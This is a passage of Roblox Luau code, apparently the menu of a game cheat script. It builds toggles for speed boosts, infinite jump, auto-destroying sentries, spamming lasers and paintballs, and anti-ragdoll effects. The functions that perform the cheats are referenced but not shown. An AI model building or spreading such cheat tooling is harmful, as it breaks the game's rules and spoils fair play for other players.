	textLabel8.Text = "0%"
	textLabel8.TextColor3 = Color3.fromRGB(190, 190, 190)
	textLabel8.Font = Enum.Font.GothamBold
	textLabel8.TextSize = 10
	textLabel8.TextXAlignment = Enum.TextXAlignment.Left
	textLabel8.ZIndex = 17
	local frame6 = Instance.new("Frame", v12)
	frame6.Size = UDim2.new(1, -54, 0, 12)
	frame6.Position = UDim2.new(0, 42, 0, 32)
	frame6.BackgroundColor3 = Color3.fromRGB(2, 2, 2)
	frame6.BorderSizePixel = 0
	frame6.ClipsDescendants = true
	frame6.ZIndex = 17
	Instance.new("UICorner", frame6).CornerRadius = UDim.new(1, 0)
	Instance.new("UIStroke", frame6).Color = Color3.fromRGB(49, 49, 49)
	local frame7 = Instance.new("Frame", frame6)
	frame7.Size = UDim2.new(0, 0, 1, 0)
	frame7.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
	frame7.BorderSizePixel = 0
	frame7.ZIndex = 18
	Instance.new("UICorner", frame7).CornerRadius = UDim.new(1, 0)
	func36(
		frame7,
		{Color3.fromRGB(85, 85, 85), Color3.fromRGB(109, 109, 109), Color3.fromRGB(165, 165, 165)},
		90
	)
	v15.MouseButton1Click:Connect(function()
		flag5 = not flag5
		local v1 = flag5
		setSwitchVisual(v13, v14, v1)

		if v1 then
			func4()
		else
			func5()
			frame7.Size = UDim2.new(0, 0, 1, 0)
			textLabel8.Text = "0%"
		end

		func16()
	end)
	local num3 = 0
	RunService.RenderStepped:Connect(function(deltaTime)
		if not flag5 then
			return
		end

		num3 = num3 + deltaTime / 0.5

		if num3 >= 1 then
			num3 = 0
		end

		local v1 = math.clamp(num3, 0, 1)
		frame7.Size = UDim2.new(v1, 0, 1, 0)
		textLabel8.Text = math.floor(v1 * 100 + 0.5) .. "%"
	end)
	nsCard = func40(scrollingFrame, 208, 36)
	nsLbl = Instance.new("TextLabel", nsCard)
	local nsLblRef = nsLbl
	nsLblRef.Size = UDim2.new(0, 78, 1, 0)
	nsLblRef.Position = UDim2.new(0, 8, 0, 0)
	nsLblRef.BackgroundTransparency = 1
	nsLblRef.Text = "Speed Normal"
	nsLblRef.TextColor3 = Color3.fromRGB(190, 190, 190)
	nsLblRef.Font = Enum.Font.GothamBold
	nsLblRef.TextSize = 11
	nsLblRef.TextXAlignment = Enum.TextXAlignment.Left
	nsLblRef.ZIndex = 17
	nsBox = Instance.new("TextBox", nsCard)
	local nsBoxRef = nsBox
	nsBoxRef.Size = UDim2.new(0, 40, 0, 20)
	nsBoxRef.Position = UDim2.new(0, 86, 0.5, -10)
	nsBoxRef.BackgroundColor3 = Color3.fromRGB(2, 2, 2)
	nsBoxRef.Text = tostring(tbl2.normalSpeedValue)
	nsBoxRef.TextColor3 = Color3.fromRGB(190, 190, 190)
	nsBoxRef.Font = Enum.Font.GothamBold
	nsBoxRef.TextSize = 11
	nsBoxRef.BorderSizePixel = 0
	nsBoxRef.ClearTextOnFocus = false
	nsBoxRef.ZIndex = 17
	Instance.new("UICorner", nsBox).CornerRadius = UDim.new(0, 4)
	Instance.new("UIStroke", nsBox).Color = Color3.fromRGB(49, 49, 49)
	local v16, v17, v18 = func41(nsCard, UDim2.new(1, -46, 0.5, -9))
	nsSwitch = v16
	nsKnob = v17
	nsSwitchBtn = v18
	nsSwitchBtn.MouseButton1Click:Connect(function()
		tbl2.normalSpeedEnabled = true
		tbl2.carrySpeedEnabled = false
		_wasCarryingAnimal = nil
		local setSwitchVisualRef = setSwitchVisual
		setSwitchVisualRef(nsSwitch, nsKnob, true)
		setSwitchVisualRef(carrySwitch, carryKnob, false)
		func16()
	end)
	nsBox.FocusLost:Connect(function()
		local num = tonumber(nsBox.Text)
		if num and num > 0 then
			tbl2.normalSpeedValue = num
			func16()
		else
			nsBox.Text = tostring(tbl2.normalSpeedValue)
		end
	end)
	carryCard = func40(scrollingFrame, 250, 36)
	carryLbl = Instance.new("TextLabel", carryCard)
	local carryLblRef = carryLbl
	carryLblRef.Size = UDim2.new(0, 78, 1, 0)
	carryLblRef.Position = UDim2.new(0, 8, 0, 0)
	carryLblRef.BackgroundTransparency = 1
	carryLblRef.Text = "Carry Speed"
	carryLblRef.TextColor3 = Color3.fromRGB(190, 190, 190)
	carryLblRef.Font = Enum.Font.GothamBold
	carryLblRef.TextSize = 11
	carryLblRef.TextXAlignment = Enum.TextXAlignment.Left
	carryLblRef.ZIndex = 17
	carryBox = Instance.new("TextBox", carryCard)
	local carryBoxRef = carryBox
	carryBoxRef.Size = UDim2.new(0, 40, 0, 20)
	carryBoxRef.Position = UDim2.new(0, 86, 0.5, -10)
	carryBoxRef.BackgroundColor3 = Color3.fromRGB(2, 2, 2)
	carryBoxRef.Text = tostring(tbl2.carrySpeedValue)
	carryBoxRef.TextColor3 = Color3.fromRGB(190, 190, 190)
	carryBoxRef.Font = Enum.Font.GothamBold
	carryBoxRef.TextSize = 11
	carryBoxRef.BorderSizePixel = 0
	carryBoxRef.ClearTextOnFocus = false
	carryBoxRef.ZIndex = 17
	Instance.new("UICorner", carryBox).CornerRadius = UDim.new(0, 4)
	Instance.new("UIStroke", carryBox).Color = Color3.fromRGB(49, 49, 49)
	local v19, v20, v21 = func41(carryCard, UDim2.new(1, -46, 0.5, -9))
	carrySwitch = v19
	carryKnob = v20
	carrySwitchBtn = v21
	carrySwitchBtn.MouseButton1Click:Connect(function()
		tbl2.carrySpeedEnabled = true
		tbl2.normalSpeedEnabled = false
		_wasCarryingAnimal = nil
		local setSwitchVisualRef = setSwitchVisual
		setSwitchVisualRef(carrySwitch, carryKnob, true)
		setSwitchVisualRef(nsSwitch, nsKnob, false)
		func16()
	end)
	carryBox.FocusLost:Connect(function()
		local num = tonumber(carryBox.Text)
		if num and num > 0 then
			tbl2.carrySpeedValue = num
			func16()
		else
			carryBox.Text = tostring(tbl2.carrySpeedValue)
		end
	end)
	sentryCard = func40(scrollingFrame, 292, 28)
	sentryLbl = Instance.new("TextLabel", sentryCard)
	local sentryLblRef = sentryLbl
	sentryLblRef.Size = UDim2.new(0, 150, 1, 0)
	sentryLblRef.Position = UDim2.new(0, 8, 0, 0)
	sentryLblRef.BackgroundTransparency = 1
	sentryLblRef.Text = "Auto Destroy Sentry"
	sentryLblRef.TextColor3 = Color3.fromRGB(190, 190, 190)
	sentryLblRef.Font = Enum.Font.GothamBold
	sentryLblRef.TextSize = 11
	sentryLblRef.TextXAlignment = Enum.TextXAlignment.Left
	sentryLblRef.ZIndex = 17
	local v22, v23, v24 = func41(sentryCard, UDim2.new(1, -46, 0.5, -9))
	sentrySwitch = v22
	sentryKnob = v23
	sentrySwitchBtn = v24
	sentrySwitchBtn.MouseButton1Click:Connect(function()
		setDestroySentry(not tbl2.destroySentry)
		setSwitchVisual(sentrySwitch, sentryKnob, tbl2.destroySentry)
	end)
	jumpCard = func40(scrollingFrame, 326, 56)
	jumpLbl = Instance.new("TextLabel", jumpCard)
	local jumpLblRef = jumpLbl
	jumpLblRef.Size = UDim2.new(0, 120, 0, 20)
	jumpLblRef.Position = UDim2.new(0, 8, 0, 4)
	jumpLblRef.BackgroundTransparency = 1
	jumpLblRef.Text = "JUMP MODE"
	jumpLblRef.TextColor3 = Color3.fromRGB(190, 190, 190)
	jumpLblRef.Font = Enum.Font.GothamBold
	jumpLblRef.TextSize = 12
	jumpLblRef.TextXAlignment = Enum.TextXAlignment.Left
	jumpLblRef.ZIndex = 17
	local v25, v26, v27 = func41(jumpCard, UDim2.new(1, -46, 0, 5))
	jumpSwitch = v25
	jumpKnob = v26
	jumpSwitchBtn = v27
	jumpSwitchBtn.MouseButton1Click:Connect(function()
		setInfJump(not tbl2.infJumpEnabled)
		setSwitchVisual(jumpSwitch, jumpKnob, tbl2.infJumpEnabled)
		pcall(updateJumpButtons)
	end)
	holdBtn = Instance.new("TextButton", jumpCard)
	local holdBtnRef = holdBtn
	holdBtnRef.Size = UDim2.new(0.46, 0, 0, 22)
	holdBtnRef.Position = UDim2.new(0, 8, 0, 28)
	holdBtnRef.BackgroundColor3 = color
	holdBtnRef.Text = "[ HOLD ]"
	holdBtnRef.TextColor3 = color2
	holdBtnRef.Font = Enum.Font.GothamBlack
	holdBtnRef.TextSize = 11
	holdBtnRef.ZIndex = 17
	Instance.new("UICorner", holdBtn).CornerRadius = UDim.new(0, 6)
	Instance.new("UIStroke", holdBtn).Color = Color3.fromRGB(49, 49, 49)
	manualBtn = Instance.new("TextButton", jumpCard)
	local manualBtnRef = manualBtn
	manualBtnRef.Size = UDim2.new(0.46, 0, 0, 22)
	manualBtnRef.Position = UDim2.new(0.52, 0, 0, 28)
	manualBtnRef.BackgroundColor3 = color
	manualBtnRef.Text = "[ MANUAL ]"
	manualBtnRef.TextColor3 = color2
	manualBtnRef.Font = Enum.Font.GothamBlack
	manualBtnRef.TextSize = 11
	manualBtnRef.ZIndex = 17
end

local v35, v36, v37, v42, v43, v44, v49, v50, v51

do
	Instance.new("UICorner", manualBtn).CornerRadius = UDim.new(0, 6)
	Instance.new("UIStroke", manualBtn).Color = Color3.fromRGB(49, 49, 49)

	function updateJumpButtons()
		if tbl2.infJumpEnabled and tbl2.infJumpMode == "hold" then
			local holdBtnRef = holdBtn
			holdBtnRef.BackgroundColor3 = color1
			holdBtnRef.TextColor3 = color3
			local manualBtnRef = manualBtn
			manualBtnRef.BackgroundColor3 = color
			manualBtnRef.TextColor3 = color2
		elseif tbl2.infJumpEnabled and tbl2.infJumpMode == "manual" then
			local manualBtnRef1 = manualBtn
			manualBtnRef1.BackgroundColor3 = color1
			manualBtnRef1.TextColor3 = color3
			local holdBtnRef1 = holdBtn
			holdBtnRef1.BackgroundColor3 = color
			holdBtnRef1.TextColor3 = color2
		else
			local holdBtnRef2 = holdBtn
			holdBtnRef2.BackgroundColor3 = color
			holdBtnRef2.TextColor3 = color2
			local manualBtnRef2 = manualBtn
			manualBtnRef2.BackgroundColor3 = color
			manualBtnRef2.TextColor3 = color2
		end
	end

	holdBtn.MouseButton1Click:Connect(function()
		if tbl2.infJumpEnabled and tbl2.infJumpMode == "hold" then
			setInfJump(false)
		else
			setInfJumpMode("hold")
		end
		updateJumpButtons()
	end)
	manualBtn.MouseButton1Click:Connect(function()
		if tbl2.infJumpEnabled and tbl2.infJumpMode == "manual" then
			setInfJump(false)
		else
			setInfJumpMode("manual")
		end
		updateJumpButtons()
	end)
	fovCard = func40(scrollingFrame, 388, 36)
	fovLbl = Instance.new("TextLabel", fovCard)
	local fovLblRef = fovLbl
	fovLblRef.Size = UDim2.new(0, 40, 1, 0)
	fovLblRef.Position = UDim2.new(0, 8, 0, 0)
	fovLblRef.BackgroundTransparency = 1
	fovLblRef.Text = "Fov"
	fovLblRef.TextColor3 = Color3.fromRGB(190, 190, 190)
	fovLblRef.Font = Enum.Font.GothamBold
	fovLblRef.TextSize = 12
	fovLblRef.TextXAlignment = Enum.TextXAlignment.Left
	fovLblRef.ZIndex = 17
	fovBox = Instance.new("TextBox", fovCard)
	local fovBoxRef = fovBox
	fovBoxRef.Size = UDim2.new(0, 40, 0, 20)
	fovBoxRef.Position = UDim2.new(0, 50, 0.5, -10)
	fovBoxRef.BackgroundColor3 = Color3.fromRGB(2, 2, 2)
	fovBoxRef.Text = tostring(tbl2.fovValue)
	fovBoxRef.TextColor3 = Color3.fromRGB(190, 190, 190)
	fovBoxRef.Font = Enum.Font.GothamBold
	fovBoxRef.TextSize = 11
	fovBoxRef.BorderSizePixel = 0
	fovBoxRef.ClearTextOnFocus = false
	fovBoxRef.ZIndex = 17
	Instance.new("UICorner", fovBox).CornerRadius = UDim.new(0, 4)
	Instance.new("UIStroke", fovBox).Color = Color3.fromRGB(49, 49, 49)
	local v28, v29, v30 = func41(fovCard, UDim2.new(1, -46, 0.5, -9))
	fovSwitch = v28
	fovKnob = v29
	fovSwitchBtn = v30
	fovSwitchBtn.MouseButton1Click:Connect(function()
		setFovOn(not tbl2.fovEnabled)
		setSwitchVisual(fovSwitch, fovKnob, tbl2.fovEnabled)
	end)
	fovBox.FocusLost:Connect(function()
		local num = tonumber(fovBox.Text)
		if num and num > 0 then
			tbl2.fovValue = num

			if tbl2.fovEnabled then
				applyFOV()
			end

			func16()
		else
			fovBox.Text = tostring(tbl2.fovValue)
		end
	end)
	irCard = func40(scrollingFrame, 430, 56)
	irLbl = Instance.new("TextLabel", irCard)
	local irLblRef = irLbl
	irLblRef.Size = UDim2.new(0, 140, 0, 20)
	irLblRef.Position = UDim2.new(0, 8, 0, 4)
	irLblRef.BackgroundTransparency = 1
	irLblRef.Text = "INSTA REST"
	irLblRef.TextColor3 = Color3.fromRGB(190, 190, 190)
	irLblRef.Font = Enum.Font.GothamBold
	irLblRef.TextSize = 12
	irLblRef.TextXAlignment = Enum.TextXAlignment.Left
	irLblRef.ZIndex = 17
	local v31, v32, v33 = func41(irCard, UDim2.new(1, -46, 0, 5))
	irSwitch = v31
	irKnob = v32
	irSwitchBtn = v33
	irBtnMode = Instance.new("TextButton", irCard)
	local irBtnModeRef = irBtnMode
	irBtnModeRef.Size = UDim2.new(0.46, 0, 0, 22)
	irBtnModeRef.Position = UDim2.new(0, 8, 0, 28)
	irBtnModeRef.BackgroundColor3 = color
	irBtnModeRef.Text = "[ BUTTON ]"
	irBtnModeRef.TextColor3 = color2
	irBtnModeRef.Font = Enum.Font.GothamBlack
	irBtnModeRef.TextSize = 11
	irBtnModeRef.ZIndex = 17
	Instance.new("UICorner", irBtnMode).CornerRadius = UDim.new(0, 6)
	Instance.new("UIStroke", irBtnMode).Color = Color3.fromRGB(49, 49, 49)
	irManMode = Instance.new("TextButton", irCard)
	local irManModeRef = irManMode
	irManModeRef.Size = UDim2.new(0.46, 0, 0, 22)
	irManModeRef.Position = UDim2.new(0.52, 0, 0, 28)
	irManModeRef.BackgroundColor3 = color
	irManModeRef.Text = "[ MANUAL ]"
	irManModeRef.TextColor3 = color2
	irManModeRef.Font = Enum.Font.GothamBlack
	irManModeRef.TextSize = 11
	irManModeRef.ZIndex = 17
	Instance.new("UICorner", irManMode).CornerRadius = UDim.new(0, 6)
	Instance.new("UIStroke", irManMode).Color = Color3.fromRGB(49, 49, 49)
	local v34 = func40(scrollingFrame, 492, 28)
	local textLabel9 = Instance.new("TextLabel", v34)
	textLabel9.Size = UDim2.new(0, 90, 1, 0)
	textLabel9.Position = UDim2.new(0, 8, 0, 0)
	textLabel9.BackgroundTransparency = 1
	textLabel9.Text = "Anti lag"
	textLabel9.TextColor3 = Color3.fromRGB(190, 190, 190)
	textLabel9.Font = Enum.Font.GothamBold
	textLabel9.TextSize = 12
	textLabel9.TextXAlignment = Enum.TextXAlignment.Left
	textLabel9.ZIndex = 17
	v35, v36, v37 = func41(v34, UDim2.new(1, -46, 0.5, -9))
	v37.MouseButton1Click:Connect(function()
		if flag6 then
			func8()
		else
			func7()
		end

		setSwitchVisual(v35, v36, flag6)
		func16()
	end)
	apCard = func40(scrollingFrame, 526, 56)
	apLbl = Instance.new("TextLabel", apCard)
	local apLblRef = apLbl
	apLblRef.Size = UDim2.new(0, 140, 0, 20)
	apLblRef.Position = UDim2.new(0, 8, 0, 4)
	apLblRef.BackgroundTransparency = 1
	apLblRef.Text = "AUTO POTION"
	apLblRef.TextColor3 = Color3.fromRGB(190, 190, 190)
	apLblRef.Font = Enum.Font.GothamBold
	apLblRef.TextSize = 12
	apLblRef.TextXAlignment = Enum.TextXAlignment.Left
	apLblRef.ZIndex = 17
	local v38, v39, v40 = func41(apCard, UDim2.new(1, -46, 0, 5))
	apSwitch = v38
	apKnob = v39
	apSwitchBtn = v40
	apBtnMode = Instance.new("TextButton", apCard)
	local apBtnModeRef = apBtnMode
	apBtnModeRef.Size = UDim2.new(0.46, 0, 0, 22)
	apBtnModeRef.Position = UDim2.new(0, 8, 0, 28)
	apBtnModeRef.BackgroundColor3 = color
	apBtnModeRef.Text = "[ BUTTON ]"
	apBtnModeRef.TextColor3 = color2
	apBtnModeRef.Font = Enum.Font.GothamBlack
	apBtnModeRef.TextSize = 11
	apBtnModeRef.ZIndex = 17
	Instance.new("UICorner", apBtnMode).CornerRadius = UDim.new(0, 6)
	Instance.new("UIStroke", apBtnMode).Color = Color3.fromRGB(49, 49, 49)
	apManMode = Instance.new("TextButton", apCard)
	local apManModeRef = apManMode
	apManModeRef.Size = UDim2.new(0.46, 0, 0, 22)
	apManModeRef.Position = UDim2.new(0.52, 0, 0, 28)
	apManModeRef.BackgroundColor3 = color
	apManModeRef.Text = "[ MANUAL ]"
	apManModeRef.TextColor3 = color2
	apManModeRef.Font = Enum.Font.GothamBlack
	apManModeRef.TextSize = 11
	apManModeRef.ZIndex = 17
	Instance.new("UICorner", apManMode).CornerRadius = UDim.new(0, 6)
	Instance.new("UIStroke", apManMode).Color = Color3.fromRGB(49, 49, 49)
	local v41 = func40(scrollingFrame, 588, 28)
	local textLabel10 = Instance.new("TextLabel", v41)
	textLabel10.Size = UDim2.new(0, 110, 1, 0)
	textLabel10.Position = UDim2.new(0, 8, 0, 0)
	textLabel10.BackgroundTransparency = 1
	textLabel10.Text = "Highlight Skin"
	textLabel10.TextColor3 = Color3.fromRGB(190, 190, 190)
	textLabel10.Font = Enum.Font.GothamBold
	textLabel10.TextSize = 12
	textLabel10.TextXAlignment = Enum.TextXAlignment.Left
	textLabel10.ZIndex = 17
	v42, v43, v44 = func41(v41, UDim2.new(1, -46, 0.5, -9))
	v44.MouseButton1Click:Connect(function()
		flag7 = not flag7
		setSwitchVisual(v42, v43, flag7)
		func15()
		func16()
	end)
	drCard = func40(scrollingFrame, 622, 56)
	drLbl = Instance.new("TextLabel", drCard)
	local drLblRef = drLbl
	drLblRef.Size = UDim2.new(0, 140, 0, 20)
	drLblRef.Position = UDim2.new(0, 8, 0, 4)
	drLblRef.BackgroundTransparency = 1
	drLblRef.Text = "DROP"
	drLblRef.TextColor3 = Color3.fromRGB(190, 190, 190)
	drLblRef.Font = Enum.Font.GothamBold
	drLblRef.TextSize = 12
	drLblRef.TextXAlignment = Enum.TextXAlignment.Left
	drLblRef.ZIndex = 17
	local v45, v46, v47 = func41(drCard, UDim2.new(1, -46, 0, 5))
	drSwitch = v45
	drKnob = v46
	drSwitchBtn = v47
	drBtnMode = Instance.new("TextButton", drCard)
	local drBtnModeRef = drBtnMode
	drBtnModeRef.Size = UDim2.new(0.46, 0, 0, 22)
	drBtnModeRef.Position = UDim2.new(0, 8, 0, 28)
	drBtnModeRef.BackgroundColor3 = color
	drBtnModeRef.Text = "[ BUTTON ]"
	drBtnModeRef.TextColor3 = color2
	drBtnModeRef.Font = Enum.Font.GothamBlack
	drBtnModeRef.TextSize = 11
	drBtnModeRef.ZIndex = 17
	Instance.new("UICorner", drBtnMode).CornerRadius = UDim.new(0, 6)
	Instance.new("UIStroke", drBtnMode).Color = Color3.fromRGB(49, 49, 49)
	drManMode = Instance.new("TextButton", drCard)
	local drManModeRef = drManMode
	drManModeRef.Size = UDim2.new(0.46, 0, 0, 22)
	drManModeRef.Position = UDim2.new(0.52, 0, 0, 28)
	drManModeRef.BackgroundColor3 = color
	drManModeRef.Text = "[ MANUAL ]"
	drManModeRef.TextColor3 = color2
	drManModeRef.Font = Enum.Font.GothamBlack
	drManModeRef.TextSize = 11
	drManModeRef.ZIndex = 17
	Instance.new("UICorner", drManMode).CornerRadius = UDim.new(0, 6)
	Instance.new("UIStroke", drManMode).Color = Color3.fromRGB(49, 49, 49)
	local v48 = func40(scrollingFrame, 684, 28)
	local textLabel11 = Instance.new("TextLabel", v48)
	textLabel11.Size = UDim2.new(0, 90, 1, 0)
	textLabel11.Position = UDim2.new(0, 8, 0, 0)
	textLabel11.BackgroundTransparency = 1
	textLabel11.Text = "Headless"
	textLabel11.TextColor3 = Color3.fromRGB(190, 190, 190)
	textLabel11.Font = Enum.Font.GothamBold
	textLabel11.TextSize = 12
	textLabel11.TextXAlignment = Enum.TextXAlignment.Left
	textLabel11.ZIndex = 17
	v49, v50, v51 = func41(v48, UDim2.new(1, -46, 0.5, -9))
	v51.MouseButton1Click:Connect(function()
		flag8 = not flag8
		local v1 = flag8
		setSwitchVisual(v49, v50, v1)
		func12(LocalPlayer.Character, v1)
		func16()
	end)
	slvCard = func40(scrollingFrame, 718, 56)
	slvLbl = Instance.new("TextLabel", slvCard)
	local slvLblRef = slvLbl
	slvLblRef.Size = UDim2.new(0, 140, 0, 20)
	slvLblRef.Position = UDim2.new(0, 8, 0, 4)
	slvLblRef.BackgroundTransparency = 1
	slvLblRef.Text = "SPAM LASER"
	slvLblRef.TextColor3 = Color3.fromRGB(190, 190, 190)
	slvLblRef.Font = Enum.Font.GothamBold
	slvLblRef.TextSize = 12
	slvLblRef.TextXAlignment = Enum.TextXAlignment.Left
	slvLblRef.ZIndex = 17
	local v52, v53, v54 = func41(slvCard, UDim2.new(1, -46, 0, 5))
	slvSwitch = v52
	slvKnob = v53
	slvSwitchBtn = v54
end

local mobileButtons, func43

do
	slvBtnMode = Instance.new("TextButton", slvCard)
	local slvBtnModeRef = slvBtnMode
	slvBtnModeRef.Size = UDim2.new(0.46, 0, 0, 22)
	slvBtnModeRef.Position = UDim2.new(0, 8, 0, 28)
	slvBtnModeRef.BackgroundColor3 = color
	slvBtnModeRef.Text = "[ BUTTON ]"
	slvBtnModeRef.TextColor3 = color2
	slvBtnModeRef.Font = Enum.Font.GothamBlack
	slvBtnModeRef.TextSize = 11
	slvBtnModeRef.ZIndex = 17
	Instance.new("UICorner", slvBtnMode).CornerRadius = UDim.new(0, 6)
	Instance.new("UIStroke", slvBtnMode).Color = Color3.fromRGB(49, 49, 49)
	slvManMode = Instance.new("TextButton", slvCard)
	local slvManModeRef = slvManMode
	slvManModeRef.Size = UDim2.new(0.46, 0, 0, 22)
	slvManModeRef.Position = UDim2.new(0.52, 0, 0, 28)
	slvManModeRef.BackgroundColor3 = color
	slvManModeRef.Text = "[ MANUAL ]"
	slvManModeRef.TextColor3 = color2
	slvManModeRef.Font = Enum.Font.GothamBlack
	slvManModeRef.TextSize = 11
	slvManModeRef.ZIndex = 17
	Instance.new("UICorner", slvManMode).CornerRadius = UDim.new(0, 6)
	Instance.new("UIStroke", slvManMode).Color = Color3.fromRGB(49, 49, 49)
	ragCard = func40(scrollingFrame, 780, 28)
	ragLbl = Instance.new("TextLabel", ragCard)
	local ragLblRef = ragLbl
	ragLblRef.Size = UDim2.new(0, 120, 1, 0)
	ragLblRef.Position = UDim2.new(0, 8, 0, 0)
	ragLblRef.BackgroundTransparency = 1
	ragLblRef.Text = "Anti Ragdoll"
	ragLblRef.TextColor3 = Color3.fromRGB(190, 190, 190)
	ragLblRef.Font = Enum.Font.GothamBold
	ragLblRef.TextSize = 12
	ragLblRef.TextXAlignment = Enum.TextXAlignment.Left
	ragLblRef.ZIndex = 17
	local v55, v56, v57 = func41(ragCard, UDim2.new(1, -46, 0.5, -9))
	ragSwitch = v55
	ragKnob = v56
	ragSwitchBtn = v57
	ragSwitchBtn.MouseButton1Click:Connect(function()
		setAntiRagdoll(not St.antiRagdoll)
		setSwitchVisual(ragSwitch, ragKnob, tbl2.antiRagdollEnabled)
	end)
	spvCard = func40(scrollingFrame, 814, 56)
	spvLbl = Instance.new("TextLabel", spvCard)
	local spvLblRef = spvLbl
	spvLblRef.Size = UDim2.new(0, 150, 0, 20)
	spvLblRef.Position = UDim2.new(0, 8, 0, 4)
	spvLblRef.BackgroundTransparency = 1
	spvLblRef.Text = "SPAM PAITBALL"
	spvLblRef.TextColor3 = Color3.fromRGB(190, 190, 190)
	spvLblRef.Font = Enum.Font.GothamBold
	spvLblRef.TextSize = 12
	spvLblRef.TextXAlignment = Enum.TextXAlignment.Left
	spvLblRef.ZIndex = 17
	local v58, v59, v60 = func41(spvCard, UDim2.new(1, -46, 0, 5))
	spvSwitch = v58
	spvKnob = v59
	spvSwitchBtn = v60
	spvBtnMode = Instance.new("TextButton", spvCard)
	local spvBtnModeRef = spvBtnMode
	spvBtnModeRef.Size = UDim2.new(0.46, 0, 0, 22)
	spvBtnModeRef.Position = UDim2.new(0, 8, 0, 28)
	spvBtnModeRef.BackgroundColor3 = color
	spvBtnModeRef.Text = "[ BUTTON ]"
	spvBtnModeRef.TextColor3 = color2
	spvBtnModeRef.Font = Enum.Font.GothamBlack
	spvBtnModeRef.TextSize = 11
	spvBtnModeRef.ZIndex = 17
	Instance.new("UICorner", spvBtnMode).CornerRadius = UDim.new(0, 6)
	Instance.new("UIStroke", spvBtnMode).Color = Color3.fromRGB(49, 49, 49)
	spvManMode = Instance.new("TextButton", spvCard)
	local spvManModeRef = spvManMode
	spvManModeRef.Size = UDim2.new(0.46, 0, 0, 22)
	spvManModeRef.Position = UDim2.new(0.52, 0, 0, 28)
	spvManModeRef.BackgroundColor3 = color
	spvManModeRef.Text = "[ MANUAL ]"
	spvManModeRef.TextColor3 = color2
	spvManModeRef.Font = Enum.Font.GothamBlack
	spvManModeRef.TextSize = 11
	spvManModeRef.ZIndex = 17
	Instance.new("UICorner", spvManMode).CornerRadius = UDim.new(0, 6)
	Instance.new("UIStroke", spvManMode).Color = Color3.fromRGB(49, 49, 49)
	gumCard = func40(scrollingFrame, 876, 28)
	gumLbl = Instance.new("TextLabel", gumCard)
	local gumLblRef = gumLbl
	gumLblRef.Size = UDim2.new(0, 130, 1, 0)
	gumLblRef.Position = UDim2.new(0, 8, 0, 0)
	gumLblRef.BackgroundTransparency = 1
	gumLblRef.Text = "Anti Gummy Bear"
	gumLblRef.TextColor3 = Color3.fromRGB(190, 190, 190)
	gumLblRef.Font = Enum.Font.GothamBold
	gumLblRef.TextSize = 12
	gumLblRef.TextXAlignment = Enum.TextXAlignment.Left
	gumLblRef.ZIndex = 17
	local v61, v62, v63 = func41(gumCard, UDim2.new(1, -46, 0.5, -9))
	gumSwitch = v61
	gumKnob = v62
	gumSwitchBtn = v63
	gumSwitchBtn.MouseButton1Click:Connect(function()
		setAntiGummy(not St.antiGummy)
		setSwitchVisual(gumSwitch, gumKnob, tbl2.antiGummyEnabled)
	end)
	paintCard = func40(scrollingFrame, 910, 28)
	paintLbl = Instance.new("TextLabel", paintCard)
	local paintLblRef = paintLbl
	paintLblRef.Size = UDim2.new(0, 150, 1, 0)
	paintLblRef.Position = UDim2.new(0, 8, 0, 0)
	paintLblRef.BackgroundTransparency = 1
	paintLblRef.Text = "Anti Paintball Gun"
	paintLblRef.TextColor3 = Color3.fromRGB(190, 190, 190)
	paintLblRef.Font = Enum.Font.GothamBold
	paintLblRef.TextSize = 12
	paintLblRef.TextXAlignment = Enum.TextXAlignment.Left
	paintLblRef.ZIndex = 17
	local v64, v65, v66 = func41(paintCard, UDim2.new(1, -46, 0.5, -9))
	paintSwitch = v64
	paintKnob = v65
	paintSwitchBtn = v66
	paintSwitchBtn.MouseButton1Click:Connect(function()
		setAntiPaint(not St.antiPaint)
		setSwitchVisual(paintSwitch, paintKnob, tbl2.antiPaintEnabled)
	end)
	boogieCard = func40(scrollingFrame, 944, 28)
	boogieLbl = Instance.new("TextLabel", boogieCard)
	local boogieLblRef = boogieLbl
	boogieLblRef.Size = UDim2.new(0, 140, 1, 0)
	boogieLblRef.Position = UDim2.new(0, 8, 0, 0)
	boogieLblRef.BackgroundTransparency = 1
	boogieLblRef.Text = "Anti Boogie Bomb"
	boogieLblRef.TextColor3 = Color3.fromRGB(190, 190, 190)
	boogieLblRef.Font = Enum.Font.GothamBold
	boogieLblRef.TextSize = 12
	boogieLblRef.TextXAlignment = Enum.TextXAlignment.Left
	boogieLblRef.ZIndex = 17
	local v67, v68, v69 = func41(boogieCard, UDim2.new(1, -46, 0.5, -9))
	boogieSwitch = v67
	boogieKnob = v68
	boogieSwitchBtn = v69
	boogieSwitchBtn.MouseButton1Click:Connect(function()
		setAntiBoogie(not St.antiBoogie)
		setSwitchVisual(boogieSwitch, boogieKnob, tbl2.antiBoogieEnabled)
	end)
	mbCard = func40(scrollingFrame, 978, 56)
	mbLbl = Instance.new("TextLabel", mbCard)
	local mbLblRef = mbLbl
	mbLblRef.Size = UDim2.new(0, 140, 0, 20)
	mbLblRef.Position = UDim2.new(0, 8, 0, 4)
	mbLblRef.BackgroundTransparency = 1
	mbLblRef.Text = "Mobile Buttons"
	mbLblRef.TextColor3 = Color3.fromRGB(190, 190, 190)
	mbLblRef.Font = Enum.Font.GothamBold
	mbLblRef.TextSize = 12
	mbLblRef.TextXAlignment = Enum.TextXAlignment.Left
	mbLblRef.ZIndex = 17
	local v70, v71, v72 = func41(mbCard, UDim2.new(1, -46, 0, 5))
	mbSwitch = v70
	mbKnob = v71
	mbSwitchBtn = v72
	mbLockBtn = Instance.new("TextButton", mbCard)
	local mbLockBtnRef = mbLockBtn
	mbLockBtnRef.Size = UDim2.new(0.46, 0, 0, 22)
	mbLockBtnRef.Position = UDim2.new(0, 8, 0, 28)
	mbLockBtnRef.BackgroundColor3 = color
	mbLockBtnRef.Text = "[ LOCK ]"
	mbLockBtnRef.TextColor3 = color2
	mbLockBtnRef.Font = Enum.Font.GothamBlack
	mbLockBtnRef.TextSize = 11
	mbLockBtnRef.ZIndex = 17
	Instance.new("UICorner", mbLockBtn).CornerRadius = UDim.new(0, 6)
	Instance.new("UIStroke", mbLockBtn).Color = Color3.fromRGB(49, 49, 49)
	mbUnlockBtn = Instance.new("TextButton", mbCard)
	local mbUnlockBtnRef = mbUnlockBtn
	mbUnlockBtnRef.Size = UDim2.new(0.46, 0, 0, 22)
	mbUnlockBtnRef.Position = UDim2.new(0.52, 0, 0, 28)
	mbUnlockBtnRef.BackgroundColor3 = color
	mbUnlockBtnRef.Text = "[ UNLOCK ]"
	mbUnlockBtnRef.TextColor3 = color2
	mbUnlockBtnRef.Font = Enum.Font.GothamBlack
	mbUnlockBtnRef.TextSize = 11
